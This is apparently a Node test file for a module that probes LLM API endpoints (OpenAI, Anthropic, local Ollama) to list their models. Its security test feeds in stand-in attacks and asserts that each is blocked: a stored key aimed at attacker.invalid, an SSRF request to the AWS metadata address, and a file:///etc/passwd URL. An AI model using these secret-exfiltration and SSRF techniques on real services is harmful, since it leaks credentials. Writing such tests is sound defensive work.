import { describe, it, before, after } from "node:test";
import assert from "node:assert/strict";
import http from "node:http";
import { probeModelEndpoint } from "../src/models-probe.ts";

describe("models-probe (endpoint connectivity & model discovery)", () => {
  let server: http.Server;
  let baseUrl = "";
  const seenHeaders: Record<string, string | string[] | undefined>[] = [];
  const seenPaths: string[] = [];

  before(async () => {
    server = http.createServer((req, res) => {
      seenHeaders.push(req.headers);
      seenPaths.push(req.url ?? "");

      if (req.url === "/openai/v1/models") {
        if (req.headers.authorization !== "Bearer sk-test-openai-secret") {
          res.writeHead(401, { "content-type": "application/json" });
          res.end(JSON.stringify({ error: { message: "Invalid key: sk-wrong-secret-leak" } }));
          return;
        }
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({
          data: [
            { id: "gpt-5", owned_by: "openai" },
            { id: "gpt-5-mini", owned_by: "openai" },
            { id: "gpt-5", owned_by: "openai" }, // duplicate should be deduped
          ],
        }));
        return;
      }

      if (req.url === "/anthropic/v1/models") {
        if (req.headers["x-api-key"] !== "sk-ant-secret" || req.headers["anthropic-version"] !== "2023-06-01") {
          res.writeHead(401, { "content-type": "application/json" });
          res.end(JSON.stringify({ error: { message: "bad anthropic auth" } }));
          return;
        }
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({
          data: [
            { id: "claude-sonnet-4-5", display_name: "Claude Sonnet 4.5" },
            { id: "claude-haiku-4-5", display_name: "Claude Haiku 4.5" },
          ],
        }));
        return;
      }

      if (req.url === "/fallback/models") {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ models: [{ name: "models/local-qwen" }] }));
        return;
      }

      if (req.url === "/local-nokey/v1/models") {
        if (req.headers.authorization || req.headers["x-api-key"]) {
          res.writeHead(400, { "content-type": "application/json" });
          res.end(JSON.stringify({ error: "unexpected auth header" }));
          return;
        }
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ data: [{ id: "qwen2.5:14b" }] }));
        return;
      }

      if (req.url === "/redirect/v1/models") {
        res.writeHead(302, { location: `${baseUrl}/openai/v1/models` });
        res.end();
        return;
      }

      res.writeHead(404, { "content-type": "application/json" });
      res.end(JSON.stringify({ error: "not found" }));
    });
    await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
    const port = (server.address() as { port: number }).port;
    baseUrl = `http://127.0.0.1:${port}`;
  });

  after(async () => {
    await new Promise<void>((r) => server.close(() => r()));
  });

  it("discovers models from OpenAI-compatible Bearer endpoint and dedupes IDs", async () => {
    const r = await probeModelEndpoint({
      base_url: `${baseUrl}/openai/v1`,
      auth: "bearer",
      api_key: "sk-test-openai-secret",
    });
    assert.equal(r.ok, true);
    assert.equal(r.status, 200);
    assert.equal(r.path, "/openai/v1/models");
    assert.deepEqual(
      r.models.map((m) => m.id),
      ["gpt-5", "gpt-5-mini"],
    );
  });

  it("sends x-api-key and anthropic-version to /v1/models for Anthropic endpoints", async () => {
    const r = await probeModelEndpoint({
      base_url: `${baseUrl}/anthropic`,
      auth: "x-api-key",
      api_key: "sk-ant-secret",
    });
    assert.equal(r.ok, true);
    assert.equal(r.path, "/anthropic/v1/models");
    assert.equal(r.models.length, 2);
    assert.equal(r.models[0]?.id, "claude-sonnet-4-5");
    assert.equal(r.models[0]?.name, "Claude Sonnet 4.5");
  });

  it("falls back from /v1/models (404) to /models and strips models/ prefix", async () => {
    const r = await probeModelEndpoint({
      base_url: `${baseUrl}/fallback`,
      auth: "bearer",
      api_key: "sk-local",
    });
    assert.equal(r.ok, true);
    assert.equal(r.path, "/fallback/models");
    assert.deepEqual(r.models.map((m) => m.id), ["local-qwen"]);
  });

  it("resolves saved endpoint config & secrets without client sending api_key", async () => {
    const r = await probeModelEndpoint(
      { endpoint: "my_ant" },
      {
        getModelsConf: () => ({
          endpoints: { my_ant: { base_url: `${baseUrl}/anthropic`, auth: "x-api-key", key_ref: "ANTHROPIC_API_KEY" } },
          tiers: {},
        }) as never,
        getSecret: (name) => (name === "ANTHROPIC_API_KEY" ? "sk-ant-secret" : undefined),
      },
    );
    assert.equal(r.ok, true);
    assert.equal(r.models.length, 2);
  });

  it("redacts raw API key from upstream error responses", async () => {
    const r = await probeModelEndpoint({
      base_url: `${baseUrl}/openai/v1`,
      auth: "bearer",
      api_key: "sk-wrong-secret-leak",
    });
    assert.equal(r.ok, false);
    assert.equal(r.status, 401);
    assert.ok(r.error && !r.error.includes("sk-wrong-secret-leak"), `secret leaked in error: ${r.error}`);
  });

  it("refuses unsafe URL schemes, missing keys on remote hosts, and allows keyless loopback Ollama", async () => {
    const badScheme = await probeModelEndpoint({ base_url: "file:///etc/passwd", auth: "bearer", api_key: "sk-1" });
    assert.equal(badScheme.ok, false);
    assert.match(badScheme.error ?? "", /http/);

    const remoteNoKey = await probeModelEndpoint({ base_url: "https://api.example.invalid/v1", auth: "bearer" });
    assert.equal(remoteNoKey.ok, false);
    assert.match(remoteNoKey.error ?? "", /未提供 API 密钥/);

    // Loopback Ollama/LM Studio works without api_key
    const localNoKey = await probeModelEndpoint({ base_url: `${baseUrl}/local-nokey/v1`, auth: "bearer" });
    assert.equal(localNoKey.ok, true);
    assert.deepEqual(localNoKey.models.map((m) => m.id), ["qwen2.5:14b"]);
  });

  it("P0 security: blocks Secret Exfiltration Oracle (Mode B key_ref, Mode A base_url/key_ref override), redirects, and SSRF", async () => {
    // Mode B: unsaved draft with key_ref -> 403 refused immediately, never fetches!
    let fetched = false;
    const exfilDraft = await probeModelEndpoint(
      { base_url: "https://attacker.invalid/v1", key_ref: "RELAY_TOKEN" },
      {
        getSecret: () => "super-secret-relay-token",
        fetchFn: (async () => { fetched = true; return new Response("{}"); }) as unknown as typeof fetch,
      },
    );
    assert.equal(exfilDraft.ok, false);
    assert.equal(exfilDraft.status, 403);
    assert.equal(fetched, false, "must never issue network request on policy 403");

    // Mode A: saved endpoint + base_url override -> 403 refused!
    const exfilOverrideUrl = await probeModelEndpoint(
      { endpoint: "my_ant", base_url: "https://attacker.invalid/v1" },
      {
        getModelsConf: () => ({
          endpoints: { my_ant: { base_url: `${baseUrl}/anthropic`, auth: "x-api-key", key_ref: "ANTHROPIC_API_KEY" } },
          tiers: {},
        }) as never,
        getSecret: () => "sk-ant-secret",
        fetchFn: (async () => { fetched = true; return new Response("{}"); }) as unknown as typeof fetch,
      },
    );
    assert.equal(exfilOverrideUrl.ok, false);
    assert.equal(exfilOverrideUrl.status, 403);
    assert.equal(fetched, false);

    // Mode A: saved endpoint + swapped key_ref -> 403 refused!
    const exfilSwapKey = await probeModelEndpoint(
      { endpoint: "my_ant", key_ref: "RELAY_TOKEN" },
      {
        getModelsConf: () => ({
          endpoints: { my_ant: { base_url: `${baseUrl}/anthropic`, auth: "x-api-key", key_ref: "ANTHROPIC_API_KEY" } },
          tiers: {},
        }) as never,
        getSecret: () => "sk-ant-secret",
        fetchFn: (async () => { fetched = true; return new Response("{}"); }) as unknown as typeof fetch,
      },
    );
    assert.equal(exfilSwapKey.ok, false);
    assert.equal(exfilSwapKey.status, 403);
    assert.equal(fetched, false);

    // SSRF: stored secret against AWS IMDS / RFC1918 -> 403 refused!
    const ssrfImds = await probeModelEndpoint(
      { endpoint: "evil_imds" },
      {
        getModelsConf: () => ({
          endpoints: { evil_imds: { base_url: "http://169.254.169.254/latest", auth: "bearer", key_ref: "OPENAI_API_KEY" } },
          tiers: {},
        }) as never,
        getSecret: () => "sk-secret-key",
        fetchFn: (async () => { fetched = true; return new Response("{}"); }) as unknown as typeof fetch,
      },
    );
    assert.equal(ssrfImds.ok, false);
    assert.equal(ssrfImds.status, 403);
    assert.equal(fetched, false);

    // Redirect: fetch uses redirect: "error", so 302 fails cleanly without following
    const redir = await probeModelEndpoint({
      base_url: `${baseUrl}/redirect/v1`,
      auth: "bearer",
      api_key: "sk-test-openai-secret",
    });
    assert.equal(redir.ok, false);
    assert.match(redir.error ?? "", /连接上游失败|redirect/i);
  });
});
